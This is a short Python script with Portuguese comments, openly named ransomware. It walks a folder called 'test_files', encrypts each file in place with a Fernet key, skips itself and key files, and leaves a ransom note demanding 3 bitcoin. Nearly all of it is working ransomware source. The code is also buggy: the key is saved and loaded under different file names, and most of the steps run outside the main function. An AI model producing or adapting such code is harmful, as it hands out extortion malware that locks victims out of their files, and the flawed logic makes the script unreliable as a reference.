from cryptography.fernet import Fernet 
import os

#1. Chave de criptografia e salva 

def gerar_chave ():
    chave = Fernet.generate_key() 
    with open ("chave.key", "wb") as chave_file:
        chave_file.write (chave)

# Carregar a chave salva 
def carregar_chave():
 return open ("chave_key", "rb").read()

#3. Criptografar e um único arquivo
def criptografar_arquivo(arquivo, chave): 
    f = Fernet(chave)
    with open(arquivo,"rb") as file:
        dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file: 
            file.write(dados_encriptados)

#4 Encontrar arquivos para criptografar 
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz,nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5.Mensaagem de resgate 
def criar_mensagem_restage():
    with open ("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados\n")
        f.write("Envia 3 bitcoin para o endereço A e envia o comprovante\n")
        f.write("Depois disso enviaremos a chave para você  recuperar o seus dados\n")

#6. Execução 
def main(): 
    gerar_chave()
chaves = carregar_chave()
arquivos = encontrar_arquivos("test_files")
for arquivo in arquivos:
    criptografar_arquivo(arquivo, chaves)
criar_mensagem_restage() 
print("Ransoware executado ! ARQUIVOS CRIPTOGRAFADOS!")

if __name__== "__main__":
    main()  